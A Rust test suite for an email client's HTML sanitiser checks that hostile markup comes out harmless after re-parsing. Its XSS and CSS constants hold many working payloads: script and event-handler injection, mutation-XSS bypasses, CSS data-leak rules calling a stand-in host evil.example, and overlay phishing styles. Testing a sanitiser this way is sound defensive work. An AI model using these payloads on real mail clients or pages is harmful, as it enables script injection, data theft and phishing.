//! Hostile HTML. The output is parsed again with html5ever, as a browser would,
//! and every check runs on that tree.

use html5ever::tendril::TendrilSink;
use html5ever::{ParseOpts, parse_document};
use markup5ever_rcdom::{Handle, NodeData, RcDom};
use opentelex_core::store::ParsedMessage;

fn mail(html: &str) -> ParsedMessage {
    opentelex_mime::parse(
        format!("Content-Type: text/html; charset=utf-8\r\n\r\n{html}").as_bytes(),
    )
}

#[derive(Debug, Clone)]
struct Element {
    name: String,
    html: bool,
    attributes: Vec<(String, String)>,
    text: String,
}

impl Element {
    fn get(&self, name: &str) -> Option<&str> {
        self.attributes
            .iter()
            .find(|(n, _)| n == name)
            .map(|(_, value)| value.as_str())
    }
}

/// Every element of the document, with the text directly inside it.
fn dom(html: &str, scripting: bool) -> Vec<Element> {
    let mut opts = ParseOpts::default();
    opts.tree_builder.scripting_enabled = scripting;
    // Dropping a node empties its descendants, so the tree has to stay alive.
    let tree = parse_document(RcDom::default(), opts).one(html);
    let mut out = Vec::new();
    let mut stack: Vec<Handle> = vec![tree.document.clone()];
    while let Some(node) = stack.pop() {
        if let NodeData::Element { name, attrs, .. } = &node.data {
            let text = node
                .children
                .borrow()
                .iter()
                .filter_map(|child| match &child.data {
                    NodeData::Text { contents } => Some(contents.borrow().to_string()),
                    _ => None,
                })
                .collect();
            out.push(Element {
                name: name.local.to_string(),
                html: name.ns == html5ever::ns!(html),
                attributes: attrs
                    .borrow()
                    .iter()
                    .map(|a| (a.name.local.to_string(), a.value.to_string()))
                    .collect(),
                text,
            });
        }
        assert!(
            !matches!(node.data, NodeData::Comment { .. }),
            "comment in {html}"
        );
        stack.extend(node.children.borrow().iter().rev().cloned());
    }
    out
}

const TAGS: &[&str] = &[
    "html",
    "head",
    "body",
    "a",
    "abbr",
    "address",
    "article",
    "b",
    "big",
    "blockquote",
    "br",
    "caption",
    "center",
    "code",
    "col",
    "colgroup",
    "dd",
    "details",
    "div",
    "dl",
    "dt",
    "em",
    "font",
    "footer",
    "h1",
    "h2",
    "h3",
    "h4",
    "h5",
    "h6",
    "header",
    "hr",
    "i",
    "img",
    "li",
    "main",
    "nav",
    "ol",
    "p",
    "pre",
    "s",
    "section",
    "small",
    "span",
    "strike",
    "strong",
    "style",
    "sub",
    "summary",
    "sup",
    "table",
    "tbody",
    "td",
    "tfoot",
    "th",
    "thead",
    "tr",
    "tt",
    "u",
    "ul",
];

/// Undoes CSS escapes and comments the way a browser's tokeniser does.
fn css_plain(css: &str) -> String {
    let mut out = String::new();
    let mut chars = css.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '/' && chars.peek() == Some(&'*') {
            chars.next();
            let mut last = ' ';
            for c in chars.by_ref() {
                if last == '*' && c == '/' {
                    break;
                }
                last = c;
            }
        } else if c == '\\' {
            let mut hex = String::new();
            while hex.len() < 6 && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                hex.extend(chars.next());
            }
            if hex.is_empty() {
                out.extend(chars.next());
            } else {
                if chars.peek().is_some_and(|c| c.is_whitespace()) {
                    chars.next();
                }
                out.extend(u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32));
            }
        } else {
            out.push(c.to_ascii_lowercase());
        }
    }
    out
}

/// Removes quoted strings, which are inert once nothing can load.
fn without_strings(css: &str) -> String {
    css.split('"').step_by(2).collect()
}

fn check_css(css: &str, context: &str) {
    let plain = css_plain(css);
    for (at, _) in plain.match_indices("url(") {
        let target = plain[at + 4..].trim_start_matches(['"', '\'', ' ']);
        assert!(
            target.starts_with("cid:") || target.starts_with("data:image/"),
            "CSS loads {target:?} in {context}"
        );
        assert!(!target.starts_with("data:image/svg"), "svg in {context}");
    }
    let code = without_strings(&plain);
    for bad in [
        "@import",
        "@font-face",
        "@namespace",
        "@charset",
        "image-set",
        "image(",
        "src(",
        "element(",
        "cross-fade",
        "expression",
        "behavior",
        "-moz-binding",
        "javascript",
        "fixed",
        "absolute",
        "sticky",
        "z-index",
        "transform",
        "var(",
        "http",
        "//",
    ] {
        assert!(
            !code.contains(bad),
            "CSS contains {bad:?}: {css:?} in {context}"
        );
    }
}

/// The rules every output has to follow, whatever went in.
fn assert_safe(html: &str) -> Vec<Element> {
    for scripting in [false, true] {
        for e in dom(html, scripting) {
            assert!(e.html, "foreign element {} in {html}", e.name);
            assert!(TAGS.contains(&e.name.as_str()), "<{}> in {html}", e.name);
            for (name, value) in &e.attributes {
                assert!(!name.starts_with("on"), "{name} in {html}");
                match name.as_str() {
                    "href" => {
                        let url = ammonia::Url::parse(value).unwrap();
                        assert_eq!(e.name, "a");
                        assert!(
                            ["http", "https", "mailto"].contains(&url.scheme()),
                            "{value} in {html}"
                        );
                        assert!(e.get("rel").unwrap().contains("noreferrer"), "{html}");
                    }
                    "src" | "background" => assert!(
                        value.starts_with("cid:")
                            || ["png", "jpeg", "jpg", "gif", "webp"].iter().any(|t| value
                                .strip_prefix("data:image/")
                                .is_some_and(|v| v.starts_with(t))),
                        "{name}={value} in {html}"
                    ),
                    "data-remote-src" => {
                        assert_eq!(e.name, "img");
                        assert!(value.starts_with("https://") || value.starts_with("http://"));
                    }
                    "style" => check_css(value, html),
                    "srcset" | "action" | "formaction" | "ping" | "poster" | "data" | "srcdoc"
                    | "xlink:href" | "target" | "name" | "http-equiv" | "longdesc" | "lowsrc"
                    | "dynsrc" | "cite" => panic!("{name} in {html}"),
                    _ => {}
                }
            }
            if e.name == "style" {
                check_css(&e.text, html);
            }
        }
    }
    dom(html, false)
}

fn safe(input: &str) -> Vec<Element> {
    let html = mail(input).html.unwrap_or_default();
    let elements = assert_safe(&html);
    // Parsing and cleaning the result again must not bring anything back.
    let again = mail(&html).html.unwrap_or_default();
    assert_safe(&again);
    elements
}

/// The checks themselves have to notice unsafe output.
#[test]
fn checks_catch_unsafe_html() {
    for html in [
        "<p>x<script>1</script></p>",
        "<p>x<b onclick=x>y</b></p>",
        "<a href=\"javascript:x\" rel=noreferrer>x</a>",
        "<a href=\"https://x.example\">x</a>",
        "<img src=https://x.example/a.png>",
        "<img src=\"data:image/svg+xml,x\">",
        "<img srcset=a.png>",
        "<td><svg></svg>",
        "<p><!-- x --></p>",
        "<p style=\"background:u\\72l(//x.example)\">x</p>",
        "<p style=\"position:fi\\78 ed\">x</p>",
        "<div><style>@im\\70ort 'x'</style></div>",
        "<div><style>p{background:url(\"https://x.example\")}</style></div>",
    ] {
        assert!(
            std::panic::catch_unwind(|| assert_safe(html)).is_err(),
            "{html}"
        );
    }
}

/// Payloads from the Cure53, PortSwigger and OWASP collections and from past
/// DOMPurify, ammonia, bleach and webmail bypasses.
const XSS: &[&str] = &[
    "<script>alert(1)</script>",
    "<ScRiPt src=//evil.example/x.js></sCrIpT>",
    "<script/x>alert(1)</script/y>",
    "<img src=x onerror=alert(1)>",
    "<img/src=\"x\"/onerror=alert(1)>",
    "<img src=\"x\"onerror=\"alert(1)\">",
    "<IMG \"\"\"><SCRIPT>alert(1)</SCRIPT>\"\\>",
    "<body onload=alert(1) background=javascript:alert(1)>x",
    "<div onclick=alert(1) onmouseover='alert(2)'>x</div>",
    "<details open ontoggle=alert(1)>x</details>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror=alert(1)></video>",
    "<audio src=x onerror=alert(1)>",
    "<marquee onstart=alert(1)>x</marquee>",
    "<a href=javascript:alert(1)>x</a>",
    "<a href=\" jav&#x09;ascript:alert(1)\">x</a>",
    "<a href=\"java\nscript:alert(1)\">x</a>",
    "<a href=\"&#1;javascript:alert(1)\">x</a>",
    "<a href=\"JaVaScRiPt&colon;alert(1)\">x</a>",
    "<a href=\"vbscript:msgbox(1)\">x</a>",
    "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
    "<a href=\"data:image/png;base64,AAAA\">x</a>",
    "<a href=\"blob:https://x/1\">x</a><a href=\"file:///etc/passwd\">y</a><a href=\"/local\">z</a>",
    "<a href=\"tauri://localhost/\">x</a><a href=\"//evil.example\">y</a>",
    "<iframe src=https://evil.example srcdoc=\"<script>alert(1)</script>\"></iframe>",
    "<iframe><img src=x onerror=alert(1)></iframe>",
    "<object data=\"data:text/html,x\"><embed src=\"javascript:alert(1)\"></object>",
    "<form action=https://evil.example><input name=password><button formaction=javascript:alert(1)>x</button></form>",
    "<isindex action=javascript:alert(1) type=image>",
    "<base href=https://evil.example/><a href=x>x</a>",
    "<meta http-equiv=refresh content=\"0;url=https://evil.example\">x",
    "<link rel=stylesheet href=https://evil.example/a.css>x",
    "<svg onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><script href=https://evil.example/x.js />",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text x=20 y=20>x</text></a></svg>",
    "<svg><animate attributeName=href values=javascript:alert(1) /></svg>",
    "<svg><use href=\"data:image/svg+xml,<svg id='x'/>#x\"/></svg>",
    "<svg><foreignObject><iframe src=javascript:alert(1)></iframe></foreignObject></svg>",
    "<svg><image href=https://evil.example/x.png /></svg>",
    "<math><maction actiontype=\"statusline#x\" xlink:href=\"javascript:alert(1)\">x</maction></math>",
    "<math href=\"javascript:alert(1)\">x</math>",
    // Mutation XSS.
    "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
    "<math><mtext><table><mglyph><style><math><img src onerror=alert(1)></style>",
    "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>",
    "<svg></p><style><a id=\"</style><img src=1 onerror=alert(1)>\">",
    "<svg><p><style><!--</style><img src=x onerror=alert(1)>--></style></svg>",
    "<svg><style>&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;</style></svg>",
    "<svg><desc><style><a title=\"</style><img src onerror=alert(1)>\"></style></desc></svg>",
    "<svg><title><![CDATA[</title><img src=x onerror=alert(1)>]]></title></svg>",
    "<svg><![CDATA[><img src=x onerror=alert(1)>]]></svg>",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "<noembed><img title=\"</noembed><img src onerror=alert(1)>\"></noembed>",
    "<noframes><p title=\"</noframes><script>alert(1)</script>\"></noframes>",
    "<textarea><p title=\"</textarea><img src onerror=alert(1)>\">",
    "<title><a title=\"</title><img src onerror=alert(1)>\">",
    "<xmp><p title=\"</xmp><svg/onload=alert(1)>\">",
    "<plaintext><img src=x onerror=alert(1)>",
    "<template><img src=x onerror=alert(1)></template>",
    "<template><style></template><img src=x onerror=alert(1)></style>",
    "<select><template><img src=x onerror=alert(1)></template></select>",
    "<select><style></select><img src=x onerror=alert(1)></style>",
    "<style><img src=\"</style><img src=x onerror=alert(1)//\">",
    "<style><!--</style><script>alert(1)</script>--></style>",
    "<style>*{content:'</sty\\6ce><img src=x onerror=alert(1)>'}</style>",
    "<style>*{content:'\\3c/style\\3e\\3cimg src=x onerror=alert(1)\\3e'}</style>",
    "<!--><img src=x onerror=alert(1)>-->",
    "<!--[if gte IE 4]><script>alert(1)</script><![endif]-->",
    "<!--a--!><img src=x onerror=alert(1)>-->",
    "<![CDATA[<img src=x onerror=alert(1)>]]>",
    "<?xml-stylesheet href=\"javascript:alert(1)\"?><img src=x onerror=alert(1)>",
    "<% <!-- %> --> <script>alert(1)</script>",
    "<a title=\"&quot;&gt;&lt;img src=x onerror=alert(1)&gt;\" href=https://x.example>x</a>",
    "<img alt=\"<x\" title=\"/><img src=url404 onerror=alert(1)>\" src=cid:a>",
    "<img alt='`onerror=alert(1) ' src=cid:a>",
    "<p id=\"\u{2028}\" class='\"><script>alert(1)</script>'>x</p>",
    "<table><td background=\"javascript:alert(1)\">x</td></table>",
    "<img src=\"data:image/svg+xml;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMSk+\" alt=x>",
    "<img src=\"data:image/svg+xml,<svg onload=alert(1)>\" alt=x>",
    "<img src=\"data:text/html;base64,PHNjcmlwdD4=\" alt=x>",
    "<img src=\"data:image/png,x\" onload=alert(1)>",
    "<a href=\"https://x.example/\" ping=\"https://evil.example\" target=_top onclick=x>x</a>",
    "<div data-remote-src=https://evil.example/x.png>x</div>",
    "<custom-element onx=1 is=y>x</custom-element>",
    "<\0script>alert(1)</\0script><scr\0ipt>alert(1)</script>",
    "<img src=x:x onerror\0=alert(1) alt=x>",
    "<div style=\"color:red\" style=\"position:fixed\">x</div>",
    "<table><tr><td><svg><style><img src=x onerror=alert(1)></style></svg>",
    "<b><p><i></b><svg></i><script>alert(1)</script></svg>",
    "<a href=\"https://x.example\"><a href=\"javascript:alert(1)\">x</a></a>",
    "<audio controls><source src=https://evil.example/a.mp3></audio>x",
    "<picture><source srcset=https://evil.example/a.webp><img src=https://evil.example/a.png></picture>",
];

#[test]
fn known_payloads_are_harmless() {
    for payload in XSS {
        safe(payload);
        // The same payload inside the usual containers.
        for (before, after) in [
            ("<table><tr><td>", "</td></tr></table>"),
            ("<table>", "</table>"),
            ("<p><b><a href=https://x.example>", "</a></b></p>"),
            ("<svg>", "</svg>"),
            ("<math><mtext>", "</mtext></math>"),
            ("<style>", "</style>"),
            ("<select><option>", "</option></select>"),
            ("<!-- ", " -->"),
            ("<div title=\"", "\">x</div>"),
            (
                "<svg><foreignObject><style>",
                "</style></foreignObject></svg>",
            ),
            ("<noscript>", "</noscript>"),
        ] {
            safe(&format!("{before}{payload}{after}"));
        }
    }
}

#[test]
fn combined_payloads_are_harmless() {
    // Pairs, and pieces cut out of them, in a fixed pseudo-random order.
    let mut state = 0x2545_f491_4f6c_dd1d_u64;
    let mut below = |limit: usize| {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        (state % limit as u64) as usize
    };
    for _ in 0..4000 {
        let mut input = String::new();
        for _ in 0..3 {
            let list = if below(3) == 0 { CSS } else { XSS };
            let payload = list[below(list.len())];
            let (a, b) = (below(payload.len() + 1), below(payload.len() + 1));
            let start = payload.floor_char_boundary(a.min(b));
            let end = payload.floor_char_boundary(a.max(b));
            input.push_str(if below(2) == 0 {
                payload
            } else {
                &payload[start..end]
            });
        }
        safe(&input);
    }
}

const CSS: &[&str] = &[
    "<style>@import url(https://evil.example/a.css);</style>",
    "<style>@import 'https://evil.example/a.css';</style>",
    "<style>@\\69 mport \"//evil.example/a.css\";p{color:red}</style>",
    "<style>@im/**/port 'https://evil.example';p{color:red}</style>",
    "<style>@media all{@import url(//evil.example);p{background:url(//evil.example)}}</style>",
    "<style>@font-face{font-family:a;src:url(https://evil.example/?A);unicode-range:U+0041}</style>",
    "<style>@charset \"utf-7\";p{color:red}</style>",
    "<style>input[value^=a]{background:url(https://evil.example/a)}</style>",
    "<style>a[href^=\"https://x\"]{background-image:url(//evil.example/leak)}</style>",
    "<style>p{background:u\\72l(https://evil.example)}</style>",
    "<style>p{background:\\000075rl('https://evil.example')}</style>",
    "<style>p{background:ur/**/l(https://evil.example)}</style>",
    "<style>p{background:/*'*/url(https://evil.example)/*'*/}</style>",
    "<style>p{background:image-set(\"https://evil.example/a\" 1x)}</style>",
    "<style>p{background:-webkit-image-set(url(https://evil.example/a) 1x)}</style>",
    "<style>p{background:image\\2dset('https://evil.example/a' 1x)}</style>",
    "<style>p{background:cross-fade(url(//evil.example/a),url(//evil.example/b))}</style>",
    "<style>p{background:image('https://evil.example')}</style>",
    "<style>p{background:src('https://evil.example')}</style>",
    "<style>:root{--u:url(https://evil.example)}p{background:var(--u)}</style>",
    "<style>p{content:url(https://evil.example);cursor:url(https://evil.example),auto}</style>",
    "<style>li{list-style:url(https://evil.example)}p{border-image:url(//evil.example) 1}</style>",
    "<style>p{filter:url(https://evil.example/#a);mask:url(//evil.example);clip-path:url(//evil.example)}</style>",
    "<style>p{shape-outside:url(//evil.example);offset-path:url(//evil.example)}</style>",
    "<style>p{color:red;}}@import '//evil.example';{}</style>",
    "<style>p{x:'\n;background:url(https://evil.example)}</style>",
    "<style>p{x:\"\\\n\";background:url(https://evil.example)}</style>",
    "<style>p{background:url(https://evil.example</style>",
    "<style>p{background:url('https://evil.example\\'')}</style>",
    "<style>p{background:url( \\\n https://evil.example)}</style>",
    "<style>@keyframes x{to{background:url(//evil.example)}}p{animation:x 1s}</style>",
    "<style>@supports (display:block){p{background:url(//evil.example)}}</style>",
    "<style>@layer a{p{position:fixed}}@container (width>0){p{position:fixed}}</style>",
    "<style>p{&{position:fixed}color:red;& a{background:url(//evil.example)}}</style>",
    "<style>p{position:fi\\78 ed;top:0}div{position:/**/absolute}</style>",
    "<style media=\"x</style><script>alert(1)</script>\">p{color:red}</style>",
    "<style>@namespace url(https://evil.example);</style>",
    "<style>@page{background:url(//evil.example)}</style>",
    "<style>\u{feff}@import '//evil.example';</style>",
    "<p style=\"background:url(https://evil.example)\">x</p>",
    "<p style=\"background:&#117;rl(https://evil.example)\">x</p>",
    "<p style=\"background:u&#92;72l(https://evil.example)\">x</p>",
    "<p style='background:url(\"https://evil.example\");color:red'>x</p>",
    "<p style=\"background:url('data:image/svg+xml,<svg/>')\">x</p>",
    "<p style=\"width:expression(alert(1));behavior:url(#default#time2)\">x</p>",
    "<p style=\"-moz-binding:url(https://evil.example/x.xml#a)\">x</p>",
    "<p style=\"position:fixed;inset:0;z-index:99999;background:#fff\">Sign in again</p>",
    "<p style=\"position:absolute!important;top:-99px\">x</p>",
    "<p style=\"transform:scale(100);margin:-1000px;box-shadow:0 0 0 9999px #fff\">x</p>",
    "<table background=https://evil.example/a.png><tr><td background=//evil.example/b.png>x</td></tr></table>",
    "<body style=\"background:url(https://evil.example)\" background=https://evil.example/a.png>x</body>",
    "<img srcset=\"https://evil.example/a.png 1x, https://evil.example/b.png 2x\">",
    "<img src=\"cid:a\" srcset=\"https://evil.example/a.png 2x\" style=\"content:url(//evil.example)\">",
];

#[test]
fn css_cannot_load_or_escape() {
    for payload in CSS {
        safe(&format!("{payload}<p>x</p>"));
        safe(&format!("<svg>{payload}</svg><p>x</p>"));
        safe(&format!("<table><tr><td>{payload}<p>x</p>"));
    }
}

/// The reader compares the text of a link with its target. Text that only the
/// style sheet adds would escape that.
#[test]
fn css_cannot_add_text() {
    let link = "<a href=\"https://evil.example\">x</a>";
    for css in [
        "a::before{content:\"https://paypal.com\"}",
        "a::before{c\\6fntent:'https://paypal.com' !important}",
        "@media screen{a::after{CONTENT:\"https://\" \"paypal.com\"}}",
        "a{display:list-item;list-style:\"https://paypal.com\" inside}",
        "q{quotes:\"https://paypal.com\" \"\"}",
    ] {
        let html = mail(&format!("<style>{css}</style>{link}")).html.unwrap();
        assert!(!html.contains("paypal"), "{html}");
    }
    let html = mail("<p style='content:\"paypal\";color:red'>x</p>").html;
    assert_eq!(html.as_deref(), Some("<p style=\"color:red\">x</p>"));
    let clearfix = "<style>.c:after{content:\"\";display:table;clear:both}</style>x";
    assert!(
        mail(clearfix)
            .html
            .unwrap()
            .contains("{content:\"\";display:table;clear:both}")
    );
}

fn images(html: &str) -> (Vec<Element>, i64) {
    let m = mail(&format!("<p>text</p>{html}"));
    let found = assert_safe(&m.html.unwrap());
    (
        found.into_iter().filter(|e| e.name == "img").collect(),
        m.remote_images,
    )
}

#[test]
fn remote_images_are_held_back_and_counted() {
    let (found, count) = images(
        "<img src=\"https://a.example/1.png?a=1&amp;b=2\" width=600 alt=One srcset=\"https://a.example/2x.png 2x\">\
         <img src=\"//a.example/2.png\"><img srcset=\"https://a.example/3.png 1x\">\
         <img src=\"cid:logo@x\"><img src=\"data:image/png;base64,iVBO\nRw0K\">\
         <img src=\"ftp://a.example/x\" alt=\"kept text\"><img src=\"relative.png\">",
    );
    assert_eq!(count, 3);
    let remote: Vec<_> = found
        .iter()
        .filter_map(|e| e.get("data-remote-src"))
        .collect();
    assert_eq!(
        remote,
        [
            "https://a.example/1.png?a=1&b=2",
            "https://a.example/2.png",
            "https://a.example/3.png"
        ]
    );
    let local: Vec<_> = found.iter().filter_map(|e| e.get("src")).collect();
    assert_eq!(local, ["cid:logo@x", "data:image/png;base64,iVBORw0K"]);
    assert_eq!(found[0].get("width"), Some("600"));
    assert_eq!(found.len(), 6);
    assert_eq!(found[5].get("alt"), Some("kept text"));
}

#[test]
fn tracking_pixels_disappear() {
    for attributes in [
        "width=1 height=1",
        "width=\"1px\" height=\"1px\"",
        "width=0 height=0",
        "height=1",
        "style=\"width:1px;height:1px\"",
        "style=\"WIDTH:1px!important;heigh\\74:0\"",
        "width=1 style=\"height:1px\"",
        "style=\"max-width:0;max-height:0\"",
        "style=\"display:none\"",
        "width=100 height=100 style=\"visibility:hidden\"",
    ] {
        let (found, count) = images(&format!("<img src=https://t.example/o.gif {attributes}>"));
        assert!(found.is_empty() && count == 0, "{attributes}: {found:?}");
    }
    for attributes in [
        "width=600 height=1",
        "width=16 height=16",
        "width=\"100%\"",
        "",
    ] {
        let (found, count) = images(&format!("<img src=https://t.example/o.gif {attributes}>"));
        assert!(found.len() == 1 && count == 1, "{attributes}");
    }
}

#[test]
fn ordinary_mail_keeps_its_look() {
    let input = "<!DOCTYPE html><html><head><style type=\"text/css\">\
        @media only screen and (max-width: 600px) { .wrap { width: 100% !important; } }\
        a:hover, .btn > td { color: #336699 }</style></head>\
        <body bgcolor=\"f4f4f4\" style=\"margin:0;font-family:Arial, sans-serif\">\
        <table class=wrap width=600 align=center cellpadding=0 cellspacing=0 border=0 bgcolor=#ffffff>\
        <tr><td valign=top style=\"padding:20px 10px;background:#fff url(https://a.example/bg.png) no-repeat;border-radius:4px\" colspan=2>\
        <font face=Verdana size=2 color=red>Hi</font> <a href=\"https://a.example/x?a=1&amp;b=2\" style=\"color:#000;text-decoration:none\">link</a>\
        <o:p>office</o:p><center><b>bold</b></center></td></tr></table></body></html>";
    let found = safe(input);
    let get = |name: &str| found.iter().find(|e| e.name == name).unwrap();
    let style = &get("style").text;
    assert!(
        style.contains("@media only screen and (max-width: 600px)"),
        "{style}"
    );
    assert!(style.contains(".wrap{width:100% !important}"), "{style}");
    assert!(
        style.contains("a:hover, .btn > td{color:#336699}"),
        "{style}"
    );
    let body = get("div").get("style").unwrap();
    assert!(body.contains("background-color:#f4f4f4") && body.contains("font-family:Arial"));
    let table = get("table");
    for (name, value) in [
        ("class", "wrap"),
        ("width", "600"),
        ("align", "center"),
        ("cellpadding", "0"),
        ("bgcolor", "#ffffff"),
    ] {
        assert_eq!(table.get(name), Some(value));
    }
    let cell = get("td");
    assert_eq!(cell.get("colspan"), Some("2"));
    assert_eq!(
        cell.get("style"),
        Some("padding:20px 10px;background:#fff none no-repeat;border-radius:4px")
    );
    assert_eq!(get("font").get("face"), Some("Verdana"));
    assert_eq!(get("a").get("href"), Some("https://a.example/x?a=1&b=2"));
    assert_eq!(mail(input).text, "Hi linkoffice\nbold");
}

#[test]
fn sloppy_markup_keeps_its_structure() {
    let count = |html: &str, name: &str| safe(html).iter().filter(|e| e.name == name).count();
    assert_eq!(count("<p>a<p>b<p>c", "p"), 3);
    assert_eq!(count("<ul><li>a<li>b<ul><li>c</ul><li>d</ul>", "li"), 4);
    assert_eq!(count("<table><tr><td>a<td>b<tr><td>c</table>", "td"), 3);
    assert_eq!(count("<table><tr><td>a<td>b<tr><td>c</table>", "tr"), 2);
    assert_eq!(count("<p>a</div></p></table>b", "p"), 1);
    assert_eq!(
        mail("<p>a<table><tr><td><p>b</td></tr></table>c").text,
        "a\n\nb\n\nc"
    );
    assert_eq!(mail("1 < 2 && 3 > 2 &lt;b&gt;").text, "1 < 2 && 3 > 2 <b>");
}

#[test]
fn nothing_visible_means_no_html() {
    for html in [
        "",
        "<script>x</script>",
        "<style>p{color:red}</style>",
        "<div> &nbsp;</div>",
    ] {
        assert_eq!(mail(html).html, None, "{html}");
    }
}
